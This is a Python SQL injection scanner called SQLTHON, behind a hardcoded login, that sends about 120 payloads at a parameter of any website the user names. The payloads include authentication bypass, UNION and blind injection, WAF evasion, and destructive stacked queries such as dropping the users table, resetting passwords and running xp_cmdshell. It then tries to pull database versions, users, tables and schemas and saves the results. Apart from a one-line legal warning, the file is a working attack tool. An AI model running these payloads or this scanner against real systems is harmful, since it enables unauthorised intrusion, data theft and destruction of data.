import time

def login_creds():
    correct_username = "sqlthon"
    correct_password = "root"

    username = input("Enter username: ")
    password = input("Enter password: ")

    if username == correct_username and password == correct_password:
        time.sleep(2)
        print("[+]Access Granted System Running...")
        return True
    else:
        print("[-]Access Denied!")
        return False


if login_creds():
    print("#############################################")
    print("#                                           #")
    print("#                                           #")
    print("#               S Q L T H O N               #")
    print("#                                           #")
    print("#                                           #")
    print("#############################################")

    import requests
    import time
    import json
    import random
    import re
    from urllib.parse import urlparse, parse_qs, urlencode


    class AdvancedSQLInjectionTester:
        def __init__(self):
            self.session = requests.Session()
            self.session.headers.update({
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Content-Type': 'application/x-www-form-urlencoded',
            })
            self.vulnerable_params = []
            self.injection_type = None
            self.db_info = {}
            self.website_content = {}

            # Comprehensive list of 100+ SQL injection payloads
            self.payloads = self.generate_payloads()

        def generate_payloads(self):
            """Generate 100+ SQL injection payloads organized by type"""

            payloads = {
                'basic_authentication_bypass': [
                    "' OR '1'='1",
                    "' OR '1'='1'--",
                    "' OR '1'='1'/*",
                    "' OR 1=1--",
                    "' OR 1=1#",
                    "' OR 1=1/*",
                    "admin'--",
                    "admin'#",
                    "admin'/*",
                    "' OR 'a'='a",
                    "' OR 'x'='x",
                    "' OR 1 --",
                    "' OR 1=1 OR ''='",
                    "' OR 1=1;--",
                ],

                'union_based': [
                    "' UNION SELECT 1--",
                    "' UNION SELECT 1,2--",
                    "' UNION SELECT 1,2,3--",
                    "' UNION SELECT NULL--",
                    "' UNION SELECT NULL,NULL--",
                    "' UNION SELECT NULL,NULL,NULL--",
                    "' UNION ALL SELECT 1--",
                    "' UNION ALL SELECT 1,2--",
                    "' UNION ALL SELECT 1,2,3--",
                    "' UNION SELECT @@version--",
                    "' UNION SELECT database()--",
                    "' UNION SELECT user()--",
                    "' UNION SELECT version()--",
                    "' UNION SELECT 1,table_name FROM information_schema.tables--",
                    "' UNION SELECT 1,column_name FROM information_schema.columns--",
                ],

                'error_based': [
                    "' AND EXTRACTVALUE(1,CONCAT(0x5c,(SELECT VERSION())))--",
                    "' AND UPDATEXML(1,CONCAT(0x5c,(SELECT VERSION())),1)--",
                    "' AND 1=CAST((SELECT VERSION()) AS INT)--",
                    "' AND GTID_SUBSET(@@version,1)--",
                    "' AND ST_AsText(ST_PointFromText('point(1 1)'))--",
                    "' OR EXP(~(SELECT * FROM (SELECT VERSION())a))--",
                    "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT VERSION()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
                ],

                'time_based': [
                    "' OR SLEEP(5)--",
                    "' AND SLEEP(5)--",
                    "' OR BENCHMARK(1000000,MD5('test'))--",
                    "' AND BENCHMARK(1000000,MD5('test'))--",
                    "' OR (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                    "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                    "' OR WAITFOR DELAY '0:0:5'--",  # MSSQL
                    "' OR pg_sleep(5)--",  # PostgreSQL
                    "' OR dbms_pipe.receive_message(('a'),5)--",  # Oracle
                ],

                'stacked_queries': [
                    "'; DROP TABLE users--",
                    "'; DELETE FROM users--",
                    "'; UPDATE users SET password='hacked'--",
                    "'; INSERT INTO users (username,password) VALUES ('hacker','pass')--",
                    "'; CREATE TABLE hacked (data varchar(100))--",
                    "'; EXEC xp_cmdshell('dir')--",  # MSSQL
                    "'; EXEC master..xp_cmdshell('dir')--",  # MSSQL
                ],

                'boolean_based_blind': [
                    "' AND 1=1--",
                    "' AND 1=2--",
                    "' AND ASCII(SUBSTRING((SELECT database()),1,1))>97--",
                    "' AND LENGTH(database())=5--",
                    "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
                    "' AND EXISTS(SELECT * FROM users)--",
                    "' AND (SELECT user()) LIKE 'root%'--",
                ],

                'encoding_obfuscation': [
                    "' OR 1=1%23",  # URL encoded #
                    "' OR 1=1%2D%2D",  # URL encoded --
                    "%27%20OR%201%3D1%2D%2D",  # Fully URL encoded
                    "'/**/OR/**/1=1--",  # Comment obfuscation
                    "'%0AOR%0A1=1--",  # Newline separation
                    "'%09OR%091=1--",  # Tab separation
                    "'+(1)+'",  # Concatenation
                    "||(1=1)--",  # OR operator variation
                ],

                'no_quotes': [
                    " OR 1=1--",
                    " OR 1=1#",
                    " OR 1=1/*",
                    "1 OR 1=1",
                    "1' OR '1'='1",
                ],

                'advanced_techniques': [
                    "' AND (SELECT 1 FROM (SELECT SLEEP(5))A)--",
                    "' OR IF(1=1,SLEEP(5),0)--",  # MySQL IF
                    "' OR CASE WHEN 1=1 THEN SLEEP(5) ELSE 0 END--",  # CASE
                    "' OR (SELECT COUNT(*) FROM information_schema.columns A, information_schema.columns B, information_schema.columns C)--",
                    # Heavy query
                    "' OR (SELECT 1 FROM information_schema.tables LIMIT 1)--",
                    "' OR (SELECT @@global.version_compile_os)--",
                    "' OR (SELECT @@hostname)--",
                    "' OR (SELECT @@datadir)--",
                ],

                'database_specific': [
                    # MySQL
                    "' OR @@version LIKE '%MySQL%'--",
                    "' OR @@version_comment LIKE '%MySQL%'--",

                    # MSSQL
                    "' OR @@version LIKE '%Microsoft%'--",
                    "' OR (SELECT @@SERVERNAME)--",

                    # PostgreSQL
                    "' OR version() LIKE '%PostgreSQL%'--",

                    # Oracle
                    "' OR (SELECT banner FROM v$version) LIKE '%Oracle%'--",

                    # SQLite
                    "' OR sqlite_version() LIKE '3%'--",
                ],

                'waf_bypass': [
                    "' /*!50000OR*/ 1=1--",  # MySQL version-specific comment
                    "' /*!OR*/ 1=1--",
                    "' OR 1=1 -- -",  # Space variation
                    "' OR 1=1#",  # Hash comment
                    "' OR 1=1;%00",  # Null byte
                    "' OR 1=1/*",  # C-style comment
                    "') OR ('1'='1",  # Parenthesis
                    "' OR '1'='1' LIMIT 1--",  # LIMIT
                    "' UNION/*!50000SELECT*/ 1,2,3--",  # WAF bypass
                    "'/**/UNION/**/SELECT/**/1,2,3--",  # Space bypass
                ],

                'information_schema': [
                    "' UNION SELECT table_name,2 FROM information_schema.tables--",
                    "' UNION SELECT column_name,2 FROM information_schema.columns--",
                    "' UNION SELECT table_schema,2 FROM information_schema.tables--",
                    "' UNION SELECT TABLE_CATALOG,2 FROM information_schema.tables--",
                    "' AND (SELECT COUNT(table_name) FROM information_schema.tables) > 0--",
                    "' AND (SELECT table_name FROM information_schema.tables LIMIT 1) = 'users'--",
                ]
            }

            # Flatten all payloads into a single list
            all_payloads = []
            for category, payload_list in payloads.items():
                all_payloads.extend(payload_list)

            # Add some generated payloads to reach 100+
            for i in range(len(all_payloads), 120):
                all_payloads.append(f"' OR {i}={i}--")

            return all_payloads

        def get_normal_response(self, target_url):
            """Get the normal response from the website for comparison"""
            try:
                response = self.session.get(target_url, timeout=10)
                return response.text
            except:
                return ""

        def extract_visible_content(self, html_content):
            """Extract visible text content from HTML"""
            # Remove scripts and styles
            cleaned = re.sub(r'<script.*?</script>', '', html_content, flags=re.DOTALL)
            cleaned = re.sub(r'<style.*?</style>', '', cleaned, flags=re.DOTALL)

            # Extract text from HTML tags
            text_content = re.sub(r'<[^>]+>', ' ', cleaned)

            # Clean up whitespace
            text_content = re.sub(r'\s+', ' ', text_content)

            return text_content.strip()

        def extract_website_information(self, response_text):
            """Extract useful information from website response"""
            info = {}

            # Extract page title
            title_match = re.search(r'<title[^>]*>(.*?)</title>', response_text, re.IGNORECASE)
            if title_match:
                info['page_title'] = title_match.group(1).strip()

            # Extract meta description
            meta_match = re.search(r'<meta name="description" content="([^"]*)"', response_text, re.IGNORECASE)
            if meta_match:
                info['meta_description'] = meta_match.group(1).strip()

            # Extract headings
            headings = re.findall(r'<h[1-6][^>]*>(.*?)</h[1-6]>', response_text, re.IGNORECASE)
            if headings:
                info['headings'] = [re.sub(r'<[^>]+>', '', h).strip() for h in headings[:5]]  # First 5 headings

            # Extract forms and inputs
            forms = re.findall(r'<form[^>]*>(.*?)</form>', response_text, re.DOTALL | re.IGNORECASE)
            if forms:
                form_info = []
                for form in forms[:3]:  # First 3 forms
                    inputs = re.findall(r'<input[^>]*>', form, re.IGNORECASE)
                    input_names = []
                    for inp in inputs:
                        name_match = re.search(r'name=[\'"]([^\'"]*)[\'"]', inp)
                        if name_match:
                            input_names.append(name_match.group(1))

                    form_info.append({
                        'input_count': len(inputs),
                        'input_names': input_names
                    })
                info['forms'] = form_info

            # Extract links
            links = re.findall(r'<a[^>]*href=[\'"]([^\'"]*)[\'"][^>]*>(.*?)</a>', response_text, re.IGNORECASE)
            if links:
                info['links'] = [{'url': link[0], 'text': re.sub(r'<[^>]+>', '', link[1]).strip()[:50]} for link in
                                 links[:10]]

            # Extract visible text content
            visible_content = self.extract_visible_content(response_text)
            if len(visible_content) > 200:
                info['content_preview'] = visible_content[:200] + "..."
            else:
                info['content_preview'] = visible_content

            return info

        def test_all_payloads(self, target_url, param_name, param_value="1"):
            """Test all 100+ payloads against the target"""

            print(f"[*] Testing {len(self.payloads)} SQL injection payloads against {target_url}")
            print(f"[*] Parameter: {param_name}")
            print("[*] This may take a while...")
            print("-" * 60)

            working_payloads = []
            vulnerable = False
            normal_response = self.get_normal_response(target_url)

            for i, payload in enumerate(self.payloads, 1):
                try:
                    # Build the test URL
                    if '?' in target_url:
                        parsed = urlparse(target_url)
                        params = parse_qs(parsed.query)
                        params[param_name] = payload
                        new_query = urlencode(params, doseq=True)
                        test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
                    else:
                        test_url = f"{target_url}?{param_name}={payload}"

                    # Send request
                    start_time = time.time()
                    response = self.session.get(test_url, timeout=8)
                    response_time = time.time() - start_time

                    # Extract website information from this response
                    website_info = self.extract_website_information(response.text)
                    if website_info:
                        self.website_content[payload] = website_info

                    # Check for vulnerability indicators
                    indicators = self.check_vulnerability_indicators(response, response_time, normal_response)

                    if any(indicators.values()):
                        print(f"🚨 [{i:3d}] VULNERABLE - {payload}")
                        print(f"     Indicators: {[k for k, v in indicators.items() if v]}")

                        # Show interesting content from this payload
                        if 'content_preview' in website_info:
                            print(f"     Content: {website_info['content_preview'][:80]}...")

                        working_payloads.append({
                            'payload': payload,
                            'indicators': indicators,
                            'response_time': response_time,
                            'website_info': website_info
                        })
                        vulnerable = True
                    else:
                        if i % 20 == 0:  # Progress update every 20 payloads
                            print(f"[{i:3d}/{len(self.payloads)}] Testing...")

                    # Be respectful - small delay between requests
                    time.sleep(0.05)

                except requests.exceptions.RequestException as e:
                    print(f"❌ [{i:3d}] Error: {e}")
                    continue
                except Exception as e:
                    print(f"❌ [{i:3d}] Unexpected error: {e}")
                    continue

            return vulnerable, working_payloads

        def check_vulnerability_indicators(self, response, response_time, normal_response):
            """Check multiple indicators of SQL injection vulnerability"""

            indicators = {
                'sql_error': False,
                'database_error': False,
                'different_content': False,
                'time_delay': False,
                'union_data': False,
                'syntax_error': False,
                'warning': False
            }

            response_text = response.text.lower()

            # Check for SQL/database errors
            sql_errors = [
                'sql', 'mysql', 'oracle', 'postgresql', 'sqlite', 'database',
                'syntax', 'error', 'warning', 'exception', 'failed',
                'unclosed', 'quote', 'string', 'invalid'
            ]

            for error in sql_errors:
                if error in response_text:
                    if error in ['sql', 'mysql', 'oracle', 'postgresql', 'sqlite', 'database']:
                        indicators['database_error'] = True
                    elif error in ['syntax', 'error', 'invalid']:
                        indicators['syntax_error'] = True
                    elif error == 'warning':
                        indicators['warning'] = True
                    indicators['sql_error'] = True

            # Check for time-based delays
            if response_time > 3:
                indicators['time_delay'] = True

            # Check for UNION data (numbers 1-10 in response)
            if any(str(i) in response.text for i in range(1, 11)):
                indicators['union_data'] = True

            # Check for different content compared to normal response
            if normal_response and len(response.text) != len(normal_response):
                indicators['different_content'] = True

            return indicators

        def detect_injection_type(self, target_url, param_name, param_value):
            """Detect what type of SQL injection works"""

            print(f"[*] Detecting injection type...")

            # Use a subset of payloads for quick detection
            quick_test_payloads = {
                'boolean_based': ["' AND '1'='1", "' AND '1'='2"],
                'union_based': ["' UNION SELECT 1,2,3--", "' UNION SELECT NULL,NULL,NULL--"],
                'error_based': ["' AND EXTRACTVALUE(1,CONCAT(0x5c,(SELECT VERSION())))--"],
                'time_based': ["' OR SLEEP(3)--", "' AND SLEEP(3)--"]
            }

            for injection_type, payloads in quick_test_payloads.items():
                for payload in payloads:
                    try:
                        test_payload = f"{param_value}{payload}" if param_value else payload

                        if '?' in target_url:
                            parsed = urlparse(target_url)
                            params = parse_qs(parsed.query)
                            params[param_name] = test_payload
                            new_query = urlencode(params, doseq=True)
                            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
                        else:
                            test_url = f"{target_url}?{param_name}={test_payload}"

                        start_time = time.time()
                        response = self.session.get(test_url, timeout=10)
                        response_time = time.time() - start_time

                        # Type-specific detection
                        if injection_type == 'boolean_based':
                            true_response = self.session.get(test_url.replace("'1'='2", "'1'='1"))
                            if len(response.text) != len(true_response.text):
                                print(f"[+] Detected {injection_type} injection")
                                return injection_type

                        elif injection_type == 'time_based' and response_time > 3:
                            print(f"[+] Detected {injection_type} injection (delay: {response_time:.2f}s)")
                            return injection_type

                        elif injection_type == 'error_based':
                            if any(word in response.text.lower() for word in ['error', 'warning', 'mysql', 'sql']):
                                print(f"[+] Detected {injection_type} injection")
                                return injection_type

                        elif injection_type == 'union_based':
                            if any(str(i) in response.text for i in [1, 2, 3]):
                                print(f"[+] Detected {injection_type} injection")
                                return injection_type

                    except Exception as e:
                        continue

            print("[-] Could not determine injection type")
            return 'unknown'

        def extract_database_info(self, target_url, param_name, param_value, injection_type):
            """Extract database information using working payloads"""

            print(f"\n[+] Extracting database information using {injection_type} injection...")

            info = {}

            # Test different extraction payloads
            extraction_payloads = [
                # Version information
                (f"{param_value}' UNION SELECT 1,@@version,3--", 'version'),
                (f"{param_value}' UNION SELECT 1,version(),3--", 'version'),
                (f"{param_value}' UNION SELECT NULL,@@version,NULL--", 'version'),

                # Database name
                (f"{param_value}' UNION SELECT 1,database(),3--", 'database_name'),
                (f"{param_value}' UNION SELECT NULL,database(),NULL--", 'database_name'),

                # Current user
                (f"{param_value}' UNION SELECT 1,current_user(),3--", 'current_user'),
                (f"{param_value}' UNION SELECT 1,user(),3--", 'current_user'),
                (f"{param_value}' UNION SELECT NULL,user(),NULL--", 'current_user'),

                # Tables
                (f"{param_value}' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database()--",
                 'tables'),
                (f"{param_value}' UNION SELECT NULL,GROUP_CONCAT(table_name),NULL FROM information_schema.tables WHERE table_schema=database()--",
                 'tables'),

                # Database host
                (f"{param_value}' UNION SELECT 1,@@hostname,3--", 'hostname'),

                # All databases
                (f"{param_value}' UNION SELECT 1,GROUP_CONCAT(schema_name),3 FROM information_schema.schemata--",
                 'all_databases'),
            ]

            for payload, info_type in extraction_payloads:
                if info_type not in info:  # Don't overwrite if already found
                    result = self.execute_extraction_payload(target_url, param_name, payload, info_type)
                    if result:
                        info[info_type] = result
                        print(f"  ✅ {info_type}: {result}")

            # If no info found with UNION, try error-based
            if not info and injection_type == 'error_based':
                error_payloads = [
                    (f"{param_value}' AND EXTRACTVALUE(1,CONCAT(0x5c,(SELECT VERSION())))--", 'version'),
                    (f"{param_value}' AND EXTRACTVALUE(1,CONCAT(0x5c,(SELECT database())))--", 'database_name'),
                    (f"{param_value}' AND EXTRACTVALUE(1,CONCAT(0x5c,(SELECT user())))--", 'current_user'),
                ]

                for payload, info_type in error_payloads:
                    if info_type not in info:
                        result = self.execute_error_based_payload(target_url, param_name, payload, info_type)
                        if result:
                            info[info_type] = result
                            print(f"  ✅ {info_type}: {result}")

            return info

        def execute_extraction_payload(self, target_url, param_name, payload, info_type):
            """Execute extraction payload and return result"""
            try:
                print(f"  [*] Trying payload for {info_type}: {payload[:50]}...")

                if '?' in target_url:
                    parsed = urlparse(target_url)
                    params = parse_qs(parsed.query)
                    params[param_name] = payload
                    new_query = urlencode(params, doseq=True)
                    test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
                else:
                    test_url = f"{target_url}?{param_name}={payload}"

                response = self.session.get(test_url, timeout=10)

                # Enhanced data extraction
                extracted_data = self.extract_data_from_response(response.text, info_type)

                if extracted_data:
                    return extracted_data
                else:
                    # Fallback: return interesting parts of response
                    return self.find_interesting_data(response.text)

            except Exception as e:
                print(f"  ❌ Error extracting {info_type}: {e}")
                return None

        def execute_error_based_payload(self, target_url, param_name, payload, info_type):
            """Execute error-based payload and extract data from error messages"""
            try:
                print(f"  [*] Trying error-based payload for {info_type}: {payload[:50]}...")

                if '?' in target_url:
                    parsed = urlparse(target_url)
                    params = parse_qs(parsed.query)
                    params[param_name] = payload
                    new_query = urlencode(params, doseq=True)
                    test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
                else:
                    test_url = f"{target_url}?{param_name}={payload}"

                response = self.session.get(test_url, timeout=10)

                # Extract data from error messages
                error_patterns = [
                    r"XPATH syntax error: '([^']+)",
                    r"MySQL said: ([^\n<]+)",
                    r"SQLSTATE\[\d+\]:? ([^\n<]+)",
                    r"Warning: ([^\n<]+)",
                    r"Error: ([^\n<]+)",
                ]

                for pattern in error_patterns:
                    matches = re.findall(pattern, response.text, re.IGNORECASE)
                    if matches:
                        for match in matches:
                            if len(match) > 5 and any(keyword in match.lower() for keyword in
                                                      ['mysql', 'mariadb', 'root', 'localhost', 'version']):
                                return match

                return None

            except Exception as e:
                print(f"  ❌ Error with error-based extraction for {info_type}: {e}")
                return None

        def extract_data_from_response(self, response_text, info_type):
            """Extract specific data types from response"""

            # Look for common database information patterns
            patterns = {
                'version': [
                    r'(\d+\.\d+\.\d+\-[a-zA-Z0-9\-]+)',
                    r'(MySQL|MariaDB|PostgreSQL|Oracle)[\s\-\_]*(\d+\.\d+\.\d+)',
                    r'@@version[^>]*>([^<]+)<',
                    r'version\(\)[^>]*>([^<]+)<'
                ],
                'database_name': [
                    r'Database:\s*([^\s<]+)',
                    r'USE\s+`([^`]+)`',
                    r'Database.*?([a-zA-Z_][a-zA-Z0-9_]*)',
                    r'database\(\)[^>]*>([^<]+)<'
                ],
                'current_user': [
                    r'User:\s*([^\s<]+)',
                    r'root@',
                    r'@localhost',
                    r'([a-zA-Z0-9_]+@[a-zA-Z0-9_\.\-]+)',
                    r'user\(\)[^>]*>([^<]+)<'
                ],
                'tables': [
                    r'([a-zA-Z_][a-zA-Z0-9_]*\,[a-zA-Z_][a-zA-Z0-9_]*)',
                    r'table_name[^>]*>([^<]+)<'
                ],
                'hostname': [
                    r'@@hostname[^>]*>([^<]+)<',
                    r'hostname[^>]*>([^<]+)<'
                ],
                'all_databases': [
                    r'([a-zA-Z_][a-zA-Z0-9_]*\,[a-zA-Z_][a-zA-Z0-9_]*)',
                    r'schema_name[^>]*>([^<]+)<'
                ]
            }

            if info_type in patterns:
                for pattern in patterns[info_type]:
                    matches = re.findall(pattern, response_text, re.IGNORECASE)
                    if matches:
                        # Flatten matches and return the first substantial result
                        for match in matches:
                            if isinstance(match, tuple):
                                match = ' '.join([m for m in match if m])
                            if match and len(str(match)) > 2:
                                return str(match).strip()

            return None

        def find_interesting_data(self, response_text):
            """Find any interesting data that might be database information"""
            interesting_keywords = [
                'root', 'localhost', 'mysql', 'mariadb', 'postgresql', 'oracle',
                'database', 'version', 'user', 'table', 'schema', '127.0.0.1',
                '@@version', '@@hostname', 'database()', 'user()', 'version()'
            ]

            lines = response_text.split('\n')
            for line in lines:
                clean_line = line.strip()
                if any(keyword in clean_line.lower() for keyword in interesting_keywords):
                    if 5 < len(clean_line) < 200 and not clean_line.startswith('<'):
                        return clean_line[:100]  # Return first 100 chars

            return None

        def display_website_information(self, working_payloads):
            """Display comprehensive website information gathered from successful payloads"""

            print("\n" + "=" * 70)
            print("🌐 WEBSITE INFORMATION GATHERED")
            print("=" * 70)

            if not working_payloads:
                print("No successful payloads to analyze")
                return

            # Collect unique website information from all working payloads
            all_titles = set()
            all_content = []
            all_forms = []

            for wp in working_payloads:
                if 'website_info' in wp:
                    info = wp['website_info']

                    if 'page_title' in info and info['page_title']:
                        all_titles.add(info['page_title'])

                    if 'content_preview' in info and info['content_preview']:
                        all_content.append(info['content_preview'])

                    if 'forms' in info and info['forms']:
                        all_forms.extend(info['forms'])

            # Display findings
            if all_titles:
                print(f"\n📄 Page Titles Found: {len(all_titles)}")
                for title in list(all_titles)[:3]:  # Show first 3 titles
                    print(f"   • {title}")

            if all_content:
                print(f"\n📝 Content Previews: {len(all_content)}")
                for content in all_content[:2]:  # Show first 2 content previews
                    print(f"   • {content}")

            if all_forms:
                print(f"\n📋 Forms Detected: {len(all_forms)}")
                for form in all_forms[:3]:  # Show first 3 forms
                    input_names = form.get('input_names', [])
                    names_str = ', '.join(input_names[:3])  # Show first 3 input names
                    if len(input_names) > 3:
                        names_str += f"... (+{len(input_names) - 3} more)"
                    print(f"   • Form with {form['input_count']} inputs: {names_str}")

            # Show most interesting payload responses
            print(f"\n🎯 Most Interesting Payload Responses:")
            # Filter payloads that have website info and content preview
            payloads_with_content = [wp for wp in working_payloads
                                     if 'website_info' in wp and 'content_preview' in wp['website_info']]

            if payloads_with_content:
                interesting_payloads = sorted(payloads_with_content,
                                              key=lambda x: len(x['website_info']['content_preview']),
                                              reverse=True)[:3]

                for i, wp in enumerate(interesting_payloads, 1):
                    content = wp['website_info']['content_preview']
                    print(f"\n   {i}. Payload: {wp['payload'][:30]}...")
                    print(f"      Content: {content[:80]}...")
            else:
                print("   No content-rich payloads found")

        def comprehensive_test(self, target_url, param_name, param_value="1"):
            """Run comprehensive SQL injection test"""

            print("🔍 COMPREHENSIVE SQL INJECTION TESTER")
            print("=" * 70)
            print(f"Target: {target_url}")
            print(f"Parameter: {param_name}")
            print(f"Payloads: {len(self.payloads)}")
            print("=" * 70)

            # Test all payloads
            vulnerable, working_payloads = self.test_all_payloads(target_url, param_name, param_value)

            if vulnerable:
                print(f"\n🎯 VULNERABILITY CONFIRMED!")
                print(f"✅ Found {len(working_payloads)} working payloads")

                # Show website information gathered
                self.display_website_information(working_payloads)

                # Show top working payloads by category
                categories = {}
                for wp in working_payloads:
                    payload = wp['payload']
                    if 'UNION' in payload:
                        categories['union_based'] = categories.get('union_based', 0) + 1
                    elif 'SLEEP' in payload or 'BENCHMARK' in payload:
                        categories['time_based'] = categories.get('time_based', 0) + 1
                    elif 'EXTRACTVALUE' in payload or 'UPDATEXML' in payload:
                        categories['error_based'] = categories.get('error_based', 0) + 1
                    elif 'OR' in payload and '1=1' in payload:
                        categories['boolean_based'] = categories.get('boolean_based', 0) + 1
                    else:
                        categories['other'] = categories.get('other', 0) + 1

                print("\n📊 Working Payload Categories:")
                for category, count in categories.items():
                    print(f"  {category}: {count} payloads")

                # Try to extract database information
                injection_type = self.detect_injection_type(target_url, param_name, param_value)

                db_info = {}
                if injection_type != 'unknown':
                    db_info = self.extract_database_info(target_url, param_name, param_value, injection_type)

                # Display database information
                if db_info:
                    print("\n" + "=" * 60)
                    print("📋 DATABASE INFORMATION FOUND:")
                    print("=" * 60)
                    for key, value in db_info.items():
                        print(f"  {key.replace('_', ' ').title():<20}: {value}")
                    print("=" * 60)
                else:
                    print("\n❌ No database information could be extracted automatically")
                    print("💡 Try manual testing with the working payloads")

                # Save detailed results
                self.save_results(target_url, param_name, working_payloads, db_info)

            else:
                print("\n❌ No SQL injection vulnerabilities detected")

            return vulnerable, working_payloads

        def save_results(self, target_url, param_name, working_payloads, db_info):
            """Save results to file"""
            timestamp = int(time.time())
            filename = f"sql_injection_scan_{timestamp}.json"

            # Create a serializable version of the results
            serializable_working_payloads = []
            for wp in working_payloads:
                serializable_wp = {
                    'payload': wp['payload'],
                    'response_time': wp['response_time'],
                    'indicators': wp['indicators']
                }
                if 'website_info' in wp:
                    serializable_wp['website_info'] = wp['website_info']
                serializable_working_payloads.append(serializable_wp)

            results = {
                'target_url': target_url,
                'parameter': param_name,
                'scan_date': time.ctime(),
                'total_payloads_tested': len(self.payloads),
                'working_payloads_count': len(working_payloads),
                'working_payloads': serializable_working_payloads,
                'database_info': db_info,
                'website_information': self.website_content
            }

            try:
                with open(filename, 'w', encoding='utf-8') as f:
                    json.dump(results, f, indent=2, ensure_ascii=False)
                print(f"\n💾 Full results saved to: {filename}")
            except Exception as e:
                print(f"\n❌ Error saving results: {e}")


    def main():
        print("🚀 ADVANCED SQL INJECTION SCANNER WITH 100+ PAYLOADS")
        print("⚠️  LEGAL WARNING: For authorized testing only!")
        print("=" * 70)

        tester = AdvancedSQLInjectionTester()

        target_url = input("Enter target URL: ").strip()
        if not target_url.startswith(('http://', 'https://')):
            target_url = 'http://' + target_url

        param_name = input("Enter parameter name to test: ").strip()
        param_value = input("Enter parameter value (default: 1): ").strip() or "1"

        confirm = input(f"\nTest {len(tester.payloads)} payloads against {target_url}? (y/n): ")

        if confirm.lower() == 'y':
            tester.comprehensive_test(target_url, param_name, param_value)
        else:
            print("Scan cancelled.")


    if __name__ == "__main__":
        main()










